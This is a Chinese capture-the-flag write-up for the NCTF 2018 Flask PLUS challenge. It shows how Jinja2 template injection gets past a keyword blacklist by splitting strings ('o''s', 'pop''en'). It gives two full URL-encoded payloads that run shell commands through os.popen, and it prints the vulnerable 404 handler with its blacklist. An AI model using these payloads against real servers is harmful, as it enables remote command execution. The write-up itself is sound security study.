---
title: "[NCTF 2018] Flask PLUS：Jinja 字符串相邻拼接绕过 URL 黑名单读 /Th1s_is__F1114g（5 图）"
date: 2026-12-20 20:22:00 +0800
categories: [CTF竞赛]
tags: [NCTF 2018, Flask, SSTI, Jinja2, WAF 绕过, 字符串拼接, Writeup]
---

{% raw %}
第一周合集中的 NCTF 2018 Flask PLUS。fenjing 直接跑不出来，因为 404 页面的 `safe_jinja` 把整段 URL 解码后做黑名单匹配，`os`、`popen`、`__class__`、`subclasses`、`config`、`request` 等全在列表里。绕过点是 Jinja 允许字符串字面量相邻拼接：`'os'` 写成 `'o''s'`，`'popen'` 写成 `'pop''en'`，从 `lipsum.__globals__['o''s']['pop''en']` 进到命令执行，先 `ls /` 看到 `Th1s_is__F1114g`，再 `cat /Th1s_is__F1114g`。笔记完整保留两条 URL 编码 payload、5 张过程截图和 404 处理器的源码。

## [NCTF 2018]Flask PLUS
![image-20261220195815-06wd0r8](https://toxic1-sudo.github.io/assets/posts/nctf2018-flask-plus-string-concat-waf/image-20261220195815-06wd0r8.png)
和之前的一道SSTI有点像
```
http://node4.anna.nssnode.cn:24525/%7B%7B7*7%7D%7D
```
![image-20261220201923-7oyb2i0](https://toxic1-sudo.github.io/assets/posts/nctf2018-flask-plus-string-concat-waf/image-20261220201923-7oyb2i0.png)
试了fenjing
![image-20261220202056-17tll73](https://toxic1-sudo.github.io/assets/posts/nctf2018-flask-plus-string-concat-waf/image-20261220202056-17tll73.png)
跑不出来
WAF 拦的关键字是 os、popen、__class__、config、request 这些
绕过办法是 Jinja 字符串相邻拼接：'os' 写成 'o''s'，'popen' 写成 'pop''en'。
`列目录`
```
http://node4.anna.nssnode.cn:24525/%7B%7Blipsum.__globals__%5B%27o%27%27s%27%5D%5B%27pop%27%27en%27%5D%28%27ls%20%2F%27%29.read%28%29%7D%7D
```
![image-20261220202241-vdti97y](https://toxic1-sudo.github.io/assets/posts/nctf2018-flask-plus-string-concat-waf/image-20261220202241-vdti97y.png)/Th1s_is__F1114g
读取flag
```
http://node4.anna.nssnode.cn:24525/%7B%7Blipsum.__globals__%5B%27o%27%27s%27%5D%5B%27pop%27%27en%27%5D%28%27cat%20%2FTh1s_is__F1114g%27%29.read%28%29%7D%7D
```
![image-20261220202250-sdrgvot](https://toxic1-sudo.github.io/assets/posts/nctf2018-flask-plus-string-concat-waf/image-20261220202250-sdrgvot.png)
扒出来一些源码
```
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from flask import Flask,render_template,render_template_string,redirect,request,session,abort,send_from_directory
import os
from urllib import parse
app = Flask(__name__)
@app.route("/")
def index():
    "主页"
    return render_template("index2.html")
@app.errorhandler(404)
def page_not_found(e):
    def safe_jinja(s):
        blacklist = ['import','getattr','os','class','subclasses','mro','request','args','eval','if','for','subprocess','file','open','popen','builtins','compile','execfile','from_pyfile','config','local','self','item','getitem','getattribute','func_globals','__init__','join','__dict__']
        flag = True
        for no in blacklist:
            if no.lower() in s.lower():
                # print(no.lower())
                flag= False
                break
        return flag
    template = '''
{%% block body %%}
    <div class="center-content error">
        <h1>Oops! That page doesn't exist.</h1>
        <h3>%s</h3>
    </div>
{%% endblock %%}
''' % (parse.unquote(request.url))
    # print(parse.unquote(request.url), safe_jinja(parse.unquote(request.url)))
    if safe_jinja(parse.unquote(request.url)):
        return render_template_string(template), 404
    else:
        return render_template("404.html"), 404
if __name__ == "__main__":
    app.run(host='0.0.0.0',port=5000)
```
{% endraw %}
